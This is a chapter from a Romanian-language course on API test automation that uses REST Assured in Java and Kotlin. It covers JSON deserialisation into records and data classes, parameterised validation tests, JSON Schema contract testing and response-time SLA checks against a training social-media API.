Până acum am verificat câmpuri cu căi: `body("data.added_by.username", equalTo("qa_records"))`. E perfect pentru două-trei verificări. Când un test lucrează mult cu un răspuns (îl compară cu altul, îl trimite mai departe, verifică zece câmpuri), un obiect tipizat e mai sigur: compilatorul îți spune dacă ai scris greșit un nume, iar IDE-ul îți completează automat câmpurile.

![Fig. 7 — Din JSON în obiect: record (Java) și data class (Kotlin)](/images/sessions/java-kotlin-for-testing/jk_s6/fig08_mapping.png)

*Fig. 7 — Din JSON în obiect: record (Java) și data class (Kotlin):*

- **În stânga, JSON-ul real** al unei postări hapifyMe, cu nume în stil `snake_case` (`added_by`, `likes_count`, `is_edited`).
- **În dreapta, obiectul** cu nume în stil Java/Kotlin (`addedBy`, `likesCount`, `edited`), legate prin `@JsonProperty`.
- **Câmpurile gri** (`time_ago`, `user_context`, `poll` și altele) nu au corespondent în obiect.
- **Fără `@JsonIgnoreProperties(ignoreUnknown = true)`**, Jackson aruncă `UnrecognizedPropertyException` pentru ele.

### 5.2 Deserializarea în record și în data class

REST Assured detectează automat biblioteca de JSON din proiect. Cu Jackson pe classpath, `jsonPath().getObject("data", Post.class)` transformă obiectul `data` din răspuns într-un record. Iar `.body(new NewPost("..."))` face drumul invers: transformă record-ul în JSON.

```java
package eu.qualiadept.jvm.s6.api;

import com.fasterxml.jackson.annotation.JsonIgnoreProperties;
import com.fasterxml.jackson.annotation.JsonProperty;
import io.restassured.http.ContentType;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static io.restassured.RestAssured.given;
import static org.junit.jupiter.api.Assertions.*;

@JsonIgnoreProperties(ignoreUnknown = true)
record Author(String username, String name) {}

@JsonIgnoreProperties(ignoreUnknown = true)
record Post(
    int id,
    String body,
    @JsonProperty("added_by") Author addedBy,
    @JsonProperty("likes_count") int likesCount,
    @JsonProperty("is_edited") boolean edited) {}

record NewPost(String body) {}

class PostMappingTest {

    String token;

    @BeforeEach
    void login() {
        token = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON)
            .body(Map.of("first_name", "QA", "last_name", "Records",
                         "email", "qa.rec." + System.nanoTime() + "@qualiadept.eu", "password", "QaS6pass2026"))
            .post("/auth/register")
            .then().statusCode(201)
            .extract().path("data.token");
    }

    @Test
    void createdPostMapsToRecord() {
        Post post = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON)
            .auth().oauth2(token)
            .body(new NewPost("My first RestAssured test #qualiadept"))
        .when()
            .post("/posts")
        .then()
            .statusCode(201)
            .extract().jsonPath().getObject("data", Post.class);

        System.out.println(post);
        assertEquals("My first RestAssured test #qualiadept", post.body());
        assertEquals("qa_records", post.addedBy().username());
        assertEquals(0, post.likesCount());
        assertFalse(post.edited());
    }
}

```

```text
└─ PostMappingTest
Post[id=101, body=My first RestAssured test #qualiadept, addedBy=Author[username=qa_records, name=QA Records], likesCount=0, edited=false]
   ├─ createdPostMapsToRecord() ✔
Tests run: 1, Failures: 0, Errors: 0, Skipped: 0
```

Același lucru în Kotlin, cu data classes. Pentru ca Jackson să poată construi o data class (care nu are constructor fără parametri), proiectul are nevoie de modulul `jackson-module-kotlin`. Ca să fii sigur că REST Assured îl folosește, îi dai o dată, la pornirea suitei, un `ObjectMapper` creat de modul (fragment verificat după documentația oficială):

```kotlin
import com.fasterxml.jackson.module.kotlin.jacksonObjectMapper
import io.restassured.RestAssured
import io.restassured.config.ObjectMapperConfig
import io.restassured.config.RestAssuredConfig

// de exemplu într-un beforeSpec comun sau în configurația de proiect Kotest
RestAssured.config = RestAssuredConfig.config().objectMapperConfig(
    ObjectMapperConfig.objectMapperConfig().jackson2ObjectMapperFactory { _, _ -> jacksonObjectMapper() }
)
```

```kotlin
package eu.qualiadept.jvm.s6.api

import com.fasterxml.jackson.annotation.JsonIgnoreProperties
import com.fasterxml.jackson.annotation.JsonProperty
import io.kotest.core.spec.style.FunSpec
import io.kotest.matchers.shouldBe
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When

@JsonIgnoreProperties(ignoreUnknown = true)
data class Author(val username: String, val name: String)

@JsonIgnoreProperties(ignoreUnknown = true)
data class Post(
    val id: Int,
    val body: String,
    @JsonProperty("added_by") val addedBy: Author,
    @JsonProperty("likes_count") val likesCount: Int,
    @JsonProperty("is_edited") val edited: Boolean,
)

data class NewPost(val body: String)

class PostMappingSpec : FunSpec({

    test("a created post maps to a data class") {
        val token: String = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            body(mapOf("first_name" to "QA", "last_name" to "Records",
                       "email" to "qa.rec.${System.nanoTime()}@qualiadept.eu", "password" to "QaS6pass2026"))
        } When { post("/auth/register") } Then { statusCode(201) } Extract { path("data.token") }

        val post = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            auth().oauth2(token)
            body(NewPost("My first RestAssured test #qualiadept"))
        } When {
            post("/posts")
        } Then {
            statusCode(201)
        } Extract {
            jsonPath().getObject("data", Post::class.java)
        }

        println(post)
        post.addedBy.username shouldBe "qa_records"
        post.likesCount shouldBe 0
        post.edited shouldBe false
        post.copy(body = "edited locally") shouldBe post.copy(body = "edited locally")
    }
})

```

```text
└─ PostMappingSpec
Post(id=101, body=My first RestAssured test #qualiadept, addedBy=Author(username=qa_records, name=QA Records), likesCount=0, edited=false)
   ├─ a created post maps to a data class ✔
Tests run: 1, Failures: 0, Errors: 0, Skipped: 0
```

Ultimul rând din testul Kotlin arată un avantaj pe care l-ai văzut în Sesiunea 4: `copy(...)` creează o variantă modificată a obiectului, iar `equals` generat compară toate câmpurile. Poți construi ușor „răspunsul așteptat” dintr-un răspuns real, schimbând doar câmpul care te interesează.

### 5.3 Capcana câmpului nou: testul care pică fără să se fi stricat nimic

Acum un experiment făcut intenționat. Mapăm răspunsul de la `/health` pe un record **strict**, fără `@JsonIgnoreProperties`, cu doar trei câmpuri: `status`, `service`, `database`.

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;

import static io.restassured.RestAssured.given;
import static org.junit.jupiter.api.Assertions.*;

record Health(String status, String service, String database) {}   // no @JsonIgnoreProperties

class UnknownFieldTest {

    @Test
    void strictRecordBreaksWhenApiAddsAField() {
        Health h = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .accept(ContentType.JSON)
            .get("/health")
            .then().statusCode(200)
            .extract().jsonPath().getObject("data", Health.class);
        assertEquals("healthy", h.status());
    }
}

```

```text
└─ UnknownFieldTest
   ├─ strictRecordBreaksWhenApiAddsAField() ✘ UnrecognizedPropertyException: Unrecognized field "latency_ms" (class Health), not marked as ignorable (3 known properties: [status, service, database])
Tests run: 1, Failures: 1, Errors: 0, Skipped: 0
```

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.kotest.matchers.shouldBe
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When

data class Health(val status: String, val service: String, val database: String)   // strict mapping

class UnknownFieldSpec : FunSpec({
    test("a strict data class breaks when the API adds a field") {
        val h = Given { baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1") } When {
            get("/health")
        } Then {
            statusCode(200)
        } Extract {
            jsonPath().getObject("data", Health::class.java)
        }
        h.status shouldBe "healthy"
    }
})

```

```text
└─ UnknownFieldSpec
   ├─ a strict data class breaks when the API adds a field ✘ UnrecognizedPropertyException: Unrecognized field "latency_ms" (class Health), not marked as ignorable (3 known properties: [status, service, database])
Tests run: 1, Failures: 1, Errors: 0, Skipped: 0
```

Testul pică, deși serverul e perfect sănătos. Motivul: răspunsul real conține și `latency_ms`, `php_version` și `timestamp`, pe care obiectul nostru nu le cunoaște. Imaginează-ți scenariul real: echipa de backend adaugă un câmp nou, complet compatibil, iar a doua zi dimineață 300 de teste de API sunt roșii.

| Strategie | Ce verifică | Când o alegi |
|---|---|---|
| `@JsonIgnoreProperties(ignoreUnknown = true)` pe fiecare clasă | doar câmpurile pe care le-ai declarat | aproape mereu, în testele funcționale |
| configurare globală (`FAIL_ON_UNKNOWN_PROPERTIES = false` pe `ObjectMapper`) | la fel, pentru toate clasele | când ai zeci de clase de model |
| mapare strictă (implicit) | că răspunsul nu are **nimic în plus** | rar: când vrei să prinzi intenționat orice câmp nou (de exemplu, date sensibile expuse din greșeală) |
| JSON Schema (Capitolul 6) | forma întregului răspuns, cu reguli explicite | testele de contract |

#### 🕵️ Ochiul de Tester: un câmp în plus poate fi un bug de securitate

Mapare tolerantă nu înseamnă că ignori complet câmpurile noi. Dacă într-o zi răspunsul de la `/auth/me` începe să conțină `password_hash` sau `reset_token`, testele tolerante rămân verzi. Păstrează cel puțin un test de contract (o schemă cu `additionalProperties: false` pentru obiectul `user`, sau o verificare explicită că anumite chei **nu** există) pe endpoint-urile care întorc date personale.

### 5.4 Jackson, Gson sau kotlinx.serialization?

![Fig. 8 — Jackson, Gson sau kotlinx.serialization?](/images/sessions/java-kotlin-for-testing/jk_s6/fig09_json_libraries.png)

*Fig. 8 — Jackson, Gson sau kotlinx.serialization?:*

- **Jackson** e alegerea cursului, în Java și în Kotlin. REST Assured îl folosește primul dacă îl găsește.
- **Gson** (Google) e întâlnit des în proiecte mai vechi. Suportă records din versiunea 2.10 și ignoră implicit câmpurile necunoscute.
- **kotlinx.serialization** e soluția nativă Kotlin: un plugin de compilator generează codul, fără reflecție. E standardul în proiecte Kotlin pure (de exemplu cu Ktor), dar REST Assured nu îl folosește direct.

Ca să le recunoști în proiectele în care vei intra, iată aceeași deserializare cu Gson și cu kotlinx.serialization. Aceste două fragmente nu au fost rulate (bibliotecile nu există pe serverele de execuție); le-am verificat după documentația oficială.

```java
// Gson: numele JSON diferite se leagă cu @SerializedName
import com.google.gson.Gson;
import com.google.gson.annotations.SerializedName;

record GsonAuthor(String username, String name) {}
record GsonPost(int id, String body,
                @SerializedName("added_by") GsonAuthor addedBy,
                @SerializedName("likes_count") int likesCount) {}

GsonPost post = new Gson().fromJson(jsonDinRaspuns, GsonPost.class);
```

```kotlin
// kotlinx.serialization: clasele trebuie marcate @Serializable (plugin-ul de compilator generează codul)
import kotlinx.serialization.SerialName
import kotlinx.serialization.Serializable
import kotlinx.serialization.json.Json

@Serializable
data class KxAuthor(val username: String, val name: String)

@Serializable
data class KxPost(
    val id: Int,
    val body: String,
    @SerialName("added_by") val addedBy: KxAuthor,
    @SerialName("likes_count") val likesCount: Int,
)

val json = Json { ignoreUnknownKeys = true }      // implicit, câmpurile necunoscute dau eroare
val post = json.decodeFromString<KxPost>(jsonDinRaspuns)
```

#### ⚔️ Compară Java vs. Kotlin

| Aspect | ☕ Java (record) | 🟣 Kotlin (data class) |
|---|---|---|
| Declarare | `record Post(int id, String body, …) {}` | `data class Post(val id: Int, val body: String, …)` |
| Redenumire câmp | `@JsonProperty("added_by") Author addedBy` | `@JsonProperty("added_by") val addedBy: Author` |
| Ce mai trebuie pentru Jackson | nimic (records suportate din Jackson 2.12) | `jackson-module-kotlin` pe classpath |
| Câmpuri care pot lipsi | tip referință (`String`, `Integer`) care poate fi `null` | tip nullabil cu valoare implicită: `val imageUrl: String? = null` |
| Obiect „aproape la fel” | constructor nou cu toate câmpurile | `post.copy(body = "alt text")` |

#### 💡 Analogia QualiAdept: „Formularul tipizat”

Un JSON e ca o scrisoare scrisă liber: o poți citi, dar trebuie să cauți singur unde scrie suma și unde scrie data. Un obiect e ca un formular cu rubrici: „Sumă:”, „Dată:”. Deserializarea e funcționarul care copiază scrisoarea în formular. Dacă scrisoarea are un paragraf în plus pentru care nu există rubrică, un funcționar strict refuză tot formularul (eroare), iar unul tolerant îl ignoră (`ignoreUnknown`).

#### 🧪 Exercițiu de reflexie

Câmpul `image_url` e `null` în postările fără imagine. Cum l-ai declara în record și în data class, ca testul să nu pice pentru postările cu imagine și nici pentru cele fără? Ce test ai scrie ca să verifici că, după încărcarea unei imagini, câmpul nu mai e `null`?


---

### ⚡ Mini-Lab Cap. 5: Contract Câmpuri JSON (hasRequiredJsonFields)

<JavaKotlinCompiler
  challenge-id="jvm-s6-ch5"
  :title="jvm_s6_ch5_title"
  :description="jvm_s6_ch5_description"
  :initial-java="jvm_s6_ch5_initialJava"
  :initial-kotlin="jvm_s6_ch5_initialKotlin"
  :java-solution="jvm_s6_ch5_javaSolution"
  :kotlin-solution="jvm_s6_ch5_kotlinSolution"
  :hint="jvm_s6_ch5_hint"
  :test-cases="jvm_s6_ch5_tests"
/>

---

## **Capitolul 6: Validarea completă a răspunsului – coduri, schemă, timp și ciclul CRUD ✅**

**🧠 Perspectivă**

Un răspuns de API are mai multe „straturi” de corectitudine: codul de stare, conținutul câmpurilor, forma întregului document și timpul în care a venit. În QA Manual (Sesiunea 8) ai învățat familiile de coduri HTTP. Aici le transformăm în teste data-driven, adăugăm validarea de contract cu JSON Schema, măsurăm timpul de răspuns față de un SLA și punem totul cap la cap într-un ciclu CRUD complet, cu curățenie la final.

### 6.1 Codurile de stare, verificate cu date

![Fig. 9 — Coduri de stare: ce a răspuns hapifyMe și ce înseamnă](/images/sessions/java-kotlin-for-testing/jk_s6/fig07_status_codes.png)

*Fig. 9 — Coduri de stare: ce a răspuns hapifyMe și ce înseamnă:*

- **2xx (verde):** `200` la citire și modificare, `201` la creare.
- **4xx (portocaliu):** greșeala clientului: `401` fără token, `403` pe postarea altcuiva, `404` pe o postare ștearsă, `409` pentru un e-mail deja folosit, `422` pentru câmpuri invalide.
- **5xx (roșu):** greșeala serverului: `503` când baza de date e degradată (din documentație).
- **Mesajul de jos:** un test negativ bun verifică și codul, și mesajul.

Validarea la înregistrare e un exemplu perfect de test parametrizat. hapifyMe întoarce `422` cu un obiect `errors`, în care fiecare câmp greșit are propriul mesaj. Un singur test, patru rânduri de date:

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;

import java.util.Map;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;

class RegisterValidationTest {

    static final String URI = "https://apps.qualiadept.eu", PATH = "/hapifyme/api/v1";

    @ParameterizedTest(name = "{0} invalid -> 422")
    @CsvSource({
        "first_name, A,  Pop,  ana@qualiadept.eu, secret123, First name must be between 2 and 25 characters",
        "last_name,  Ana, P,   ana@qualiadept.eu, secret123, Last name must be between 2 and 25 characters",
        "email,      Ana, Pop, ana-at-qualiadept, secret123, Invalid email address",
        "password,   Ana, Pop, ana@qualiadept.eu, 1234,      Password must be at least 5 characters long"
    })
    void invalidFieldReturns422(String field, String first, String last, String email, String pw, String message) {
        given().baseUri(URI).basePath(PATH).contentType(ContentType.JSON)
            .body(Map.of("first_name", first, "last_name", last, "email", email, "password", pw))
        .when().post("/auth/register")
        .then()
            .statusCode(422)
            .body("message", equalTo("Validation failed"))
            .body("errors." + field, equalTo(message));
    }

    @Test
    void duplicateEmailReturns409() {
        given().baseUri(URI).basePath(PATH).contentType(ContentType.JSON)
            .body(Map.of("first_name", "Ana", "last_name", "Dublura", "email", "ana@qualiadept.eu", "password", "secret123"))
        .when().post("/auth/register")
        .then()
            .statusCode(409)
            .body("errors.email", equalTo("Email already in use"));
    }
}

```

```text
└─ RegisterValidationTest
   ├─ duplicateEmailReturns409() ✔
   ├─ invalidFieldReturns422()
   │  ├─ first_name invalid -> 422 ✔
   │  ├─ last_name invalid -> 422 ✔
   │  ├─ email invalid -> 422 ✔
   │  ├─ password invalid -> 422 ✔
Tests run: 5, Failures: 0, Errors: 0, Skipped: 0
```

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.kotest.datatest.withData
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import org.hamcrest.Matchers.equalTo

data class InvalidSignup(val field: String, val payload: Map<String, String>, val message: String) {
    override fun toString() = "$field invalid -> 422"
}

private val valid = mapOf("first_name" to "Ana", "last_name" to "Pop", "email" to "ana@qualiadept.eu", "password" to "secret123")

class RegisterValidationSpec : FunSpec({

    context("POST /auth/register validation") {
        withData(
            InvalidSignup("first_name", valid + ("first_name" to "A"), "First name must be between 2 and 25 characters"),
            InvalidSignup("last_name", valid + ("last_name" to "P"), "Last name must be between 2 and 25 characters"),
            InvalidSignup("email", valid + ("email" to "ana-at-qualiadept"), "Invalid email address"),
            InvalidSignup("password", valid + ("password" to "1234"), "Password must be at least 5 characters long"),
        ) { case ->
            Given {
                baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
                body(case.payload)
            } When {
                post("/auth/register")
            } Then {
                statusCode(422)
                body("errors.${case.field}", equalTo(case.message))
            }
        }
    }

    test("duplicate e-mail -> 409") {
        Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            body(valid)
        } When { post("/auth/register") } Then {
            statusCode(409)
            body("errors.email", equalTo("Email already in use"))
        }
    }
})

```

```text
└─ RegisterValidationSpec
   ├─ POST /auth/register validation -- first_name invalid -> 422 ✔
   ├─ POST /auth/register validation -- last_name invalid -> 422 ✔
   ├─ POST /auth/register validation -- email invalid -> 422 ✔
   ├─ POST /auth/register validation -- password invalid -> 422 ✔
   ├─ duplicate e-mail -> 409 ✔
Tests run: 5, Failures: 0, Errors: 0, Skipped: 0
```

Observă cum calea din aserțiune e construită din date: `"errors." + field` în Java, `"errors.${case.field}"` în Kotlin. Fiecare rând verifică exact câmpul pe care l-a stricat. Valorile alese sunt **valori-limită** (QA Manual, Sesiunea 5): un prenume de 1 caracter când minimul e 2, o parolă de 4 caractere când minimul e 5.

#### 🕵️ Ochiul de Tester: 409 îți spune că un e-mail există

Răspunsul `409 – Email already in use` e corect funcțional, dar are o consecință de securitate: oricine poate afla dacă o adresă de e-mail are cont, încercând să se înregistreze cu ea. Se numește **user enumeration**. Multe aplicații o acceptă la înregistrare (altfel utilizatorul nu ar înțelege de ce nu își poate crea contul), dar e important ca decizia să fie conștientă. Am mai observat ceva în timpii măsurați: un login cu parolă greșită a durat 518 ms, unul reușit 275 ms. O diferență mare și constantă de timp poate trăda, la rândul ei, informații. Asemenea observații merg în raportul de testare ca „riscuri de discutat”, nu ca bug-uri.

### 6.2 JSON Schema: contractul răspunsului

Aserțiunile pe câmpuri verifică **valori**. O **JSON Schema** verifică **forma** întregului răspuns: ce câmpuri sunt obligatorii, ce tip are fiecare, ce valori sunt permise. E echivalentul unui contract scris între echipa de backend și cei care folosesc API-ul.

![Fig. 10 — JSON Schema: contractul răspunsului](/images/sessions/java-kotlin-for-testing/jk_s6/fig10_json_schema.png)

*Fig. 10 — JSON Schema: contractul răspunsului:*

- **În stânga, schema:** câmpurile obligatorii (`required`) și tipurile lor.
- **Sus, răspunsul la `POST /posts`:** are toate câmpurile, cu tipurile corecte, deci trece.
- **Jos, răspunsul de eroare `401`:** nu are `data`, iar `status` nu e în lista permisă, deci pică, cu două mesaje precise.

Schema stă în `src/test/resources/schemas/post.json`:

```json
{
  "$schema": "http://json-schema.org/draft-07/schema#",
  "title": "hapifyMe post envelope",
  "type": "object",
  "required": ["success", "status", "data"],
  "properties": {
    "success": { "type": "boolean" },
    "status":  { "type": "integer", "enum": [200, 201] },
    "data": {
      "type": "object",
      "required": ["id", "body", "added_by", "likes_count", "is_edited"],
      "properties": {
        "id":          { "type": "integer" },
        "body":        { "type": "string", "minLength": 1 },
        "added_by": {
          "type": "object",
          "required": ["username", "name"],
          "properties": { "username": { "type": "string" }, "name": { "type": "string" } }
        },
        "image_url":   { "type": ["string", "null"] },
        "likes_count": { "type": "integer" },
        "is_edited":   { "type": "boolean" }
      }
    }
  }
}
```

Iar testul o folosește prin `matchesJsonSchemaInClasspath`, din modulul `json-schema-validator`:

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static io.restassured.RestAssured.given;
import static io.restassured.module.jsv.JsonSchemaValidator.matchesJsonSchemaInClasspath;
import static org.junit.jupiter.api.Assertions.*;

class PostSchemaTest {

    @Test
    void createdPostMatchesContract() {
        String token = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON)
            .body(Map.of("first_name", "QA", "last_name", "Schema",
                         "email", "qa.schema." + System.nanoTime() + "@qualiadept.eu", "password", "QaS6pass2026"))
            .post("/auth/register").then().statusCode(201).extract().path("data.token");

        given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON).auth().oauth2(token)
            .body(Map.of("body", "Contract testing #qualiadept"))
        .when().post("/posts")
        .then()
            .statusCode(201)
            .body(matchesJsonSchemaInClasspath("schemas/post.json"));
        System.out.println("schemas/post.json: OK");
    }

    @Test
    void errorEnvelopeDoesNotMatchPostContract() {
        AssertionError e = assertThrows(AssertionError.class, () ->
            given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .when().get("/auth/me")
            .then().body(matchesJsonSchemaInClasspath("schemas/post.json")));
        System.out.println(e.getMessage());
    }
}

```

```text
└─ PostSchemaTest
schemas/post.json: OK
   ├─ createdPostMatchesContract() ✔
1 expectation failed.
Response body doesn't match expectation.
Expected: The content to match the given JSON schema.
error: object has missing required properties ([data])
    pointer: ""
error: instance value (401) not found in enum (possible values: [200, 201])
    pointer: "/status"

   ├─ errorEnvelopeDoesNotMatchPostContract() ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.assertions.throwables.shouldThrow
import io.kotest.core.spec.style.FunSpec
import io.kotest.matchers.string.shouldContain
import io.restassured.http.ContentType
import io.restassured.module.jsv.JsonSchemaValidator.matchesJsonSchemaInClasspath
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When

class PostSchemaSpec : FunSpec({

    test("a created post matches the contract") {
        val token: String = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            body(mapOf("first_name" to "QA", "last_name" to "Schema",
                       "email" to "qa.schema.${System.nanoTime()}@qualiadept.eu", "password" to "QaS6pass2026"))
        } When { post("/auth/register") } Then { statusCode(201) } Extract { path("data.token") }

        Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            auth().oauth2(token)
            body(mapOf("body" to "Contract testing #qualiadept"))
        } When {
            post("/posts")
        } Then {
            statusCode(201)
            body(matchesJsonSchemaInClasspath("schemas/post.json"))
        }
        println("schemas/post.json: OK")
    }

    test("the error envelope does not match the post contract") {
        val e = shouldThrow<AssertionError> {
            Given { baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1") } When {
                get("/auth/me")
            } Then {
                body(matchesJsonSchemaInClasspath("schemas/post.json"))
            }
        }
        e.message shouldContain "missing required properties"
        println(e.message)
    }
})

```

```text
└─ PostSchemaSpec
schemas/post.json: OK
   ├─ a created post matches the contract ✔
1 expectation failed.
Response body doesn't match expectation.
Expected: The content to match the given JSON schema.
error: object has missing required properties ([data])
    pointer: ""
error: instance value (401) not found in enum (possible values: [200, 201])
    pointer: "/status"

   ├─ the error envelope does not match the post contract ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

Al doilea test arată ce primești când contractul e încălcat: validatorul îți spune exact ce lipsește (`missing required properties ([data])`) și unde (`pointer: "/status"`). E un mesaj de eroare pe care îl poți copia direct într-un raport de bug.

> 💡 Știai că? Schemele nu trebuie scrise neapărat de mână. Dacă API-ul are o documentație OpenAPI (hapifyMe are, la `/api/v1/docs`), schemele răspunsurilor se pot extrage din ea, iar testul de contract verifică atunci că serverul respectă propria documentație. E unul dintre cele mai eficiente teste pe care le poate scrie un tester: prinde în același timp bug-uri de backend și documentație învechită.

### 6.3 Timpul de răspuns și SLA-ul

Un **SLA** (Service Level Agreement) e o promisiune de performanță: „99% din cereri primesc răspuns în sub 800 ms”. Un test funcțional de API nu înlocuiește un test de performanță (cu sute de utilizatori simultani, în JMeter, Gatling sau k6), dar poate prinde devreme regresiile grosolane: un endpoint care azi răspunde în 3 secunde, iar ieri în 100 ms.

![Fig. 11 — Timp de răspuns și SLA: ce am măsurat pe hapifyMe](/images/sessions/java-kotlin-for-testing/jk_s6/fig11_response_time.png)

*Fig. 11 — Timp de răspuns și SLA: ce am măsurat pe hapifyMe:*

- **Prima cerere la `/health` a durat 875 ms:** conexiunea era „rece” (DNS, TLS, pornirea procesului pe server).
- **Cererile următoare** au venit în 100–275 ms.
- **Login-ul cu parolă greșită** a durat 518 ms, aproape dublu față de unul reușit.
- **Mesajul de jos:** nu pune SLA-ul pe o singură cerere; măsoară mai multe și verifică p90 sau maximul.

![Foto 4 — Cronometrul: SLA-ul transformă „merge repede” într-un număr verificabil](/images/sessions/java-kotlin-for-testing/photos/jk_s6_stopwatch.jpg)

*Foto 4 — Cronometrul: SLA-ul transformă „merge repede” într-un număr verificabil. Sursa: Ansgar Koreng, Wikimedia Commons, licență CC BY-SA 4.0*

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;

import java.util.ArrayList;
import java.util.List;
import java.util.Map;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;
import static org.junit.jupiter.api.Assertions.*;

class ResponseTimeTest {

    static final long SLA_MS = 800L;

    @Test
    void healthAnswersWithinSla() {
        given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
        .when().get("/health")
        .then()
            .statusCode(200)
            .time(lessThanOrEqualTo(SLA_MS));
    }

    @Test
    void tenCallsAllWithinSla() {
        List<Long> times = new ArrayList<>();
        for (int i = 0; i < 10; i++) {
            long ms = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
                .get("/health").time();
            times.add(ms);
        }
        long worst = times.stream().mapToLong(Long::longValue).max().orElseThrow();
        System.out.println("10 calls, worst = " + worst + " ms (SLA " + SLA_MS + " ms)");
        assertFalse(times.isEmpty());
        assertTrue(worst <= SLA_MS, "worst response time " + worst + " ms exceeds SLA");
    }

    @Test
    void failedLoginIsSlowerOnPurpose() {
        // hapifyMe answers a wrong password noticeably slower (518 ms measured vs 275 ms for a good one)
        AssertionError e = assertThrows(AssertionError.class, () ->
            given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
                .contentType(ContentType.JSON)
                .body(Map.of("log_email", "ana@qualiadept.eu", "log_password", "wrong"))
            .when().post("/auth/login")
            .then().statusCode(401).time(lessThanOrEqualTo(300L)));
        System.out.println(e.getMessage());
    }
}

```

```text
└─ ResponseTimeTest
1 expectation failed.
Expected response time was not a value less than or equal to <300>, was 518 milliseconds (518 milliseconds).

   ├─ failedLoginIsSlowerOnPurpose() ✔
   ├─ healthAnswersWithinSla() ✔
10 calls, worst = 120 ms (SLA 800 ms)
   ├─ tenCallsAllWithinSla() ✔
Tests run: 3, Failures: 0, Errors: 0, Skipped: 0
```

În Kotlin calculăm direct percentila 90 (p90): sortăm cei zece timpi și luăm valoarea sub care se află 90% dintre ei.

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.kotest.matchers.collections.shouldHaveSize
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import org.hamcrest.Matchers.lessThanOrEqualTo

const val SLA_MS = 800L

class ResponseTimeSpec : FunSpec({

    test("health answers within the SLA") {
        Given { baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1") } When {
            get("/health")
        } Then {
            statusCode(200)
            time(lessThanOrEqualTo(SLA_MS))
        }
    }

    test("ten calls: report the 90th percentile") {
        val times = (1..10).map {
            (Given { baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1") } When { get("/health") }).time()
        }
        times shouldHaveSize 10
        val p90 = times.sorted()[(0.9 * times.size).toInt() - 1]
        println("p90 = $p90 ms, max = ${times.max()} ms (SLA $SLA_MS ms)")
        check(p90 <= SLA_MS) { "p90 $p90 ms exceeds SLA" }
    }
})

```

```text
└─ ResponseTimeSpec
   ├─ health answers within the SLA ✔
p90 = 120 ms, max = 120 ms (SLA 800 ms)
   ├─ ten calls: report the 90th percentile ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

Timpii din aceste ieșiri provin din răspunsurile înregistrate live (cereri „calde”, de aproximativ 100–120 ms). Pe serverul real, primul test din suită poate prinde exact cererea rece de 875 ms și ar pica pragul de 800 ms. De aceea în pipeline-uri se face o cerere de „încălzire” înainte de testele cu SLA, sau se verifică percentile, nu fiecare cerere în parte.

#### 🕵️ Ochiul de Tester: pragurile de timp fac testele instabile

Un prag de timp prea strict transformă un test bun într-un test „flaky”: pică o dată pe zi, din cauza rețelei, nu a aplicației, și echipa învață să-l ignore. Reguli practice: pune pragul la 2–3× media observată, măsoară mai multe cereri și verifică un percentil, rulează testele de timp separat (cu un tag `@Tag("sla")`) și păstrează testarea reală de performanță pentru unelte dedicate.

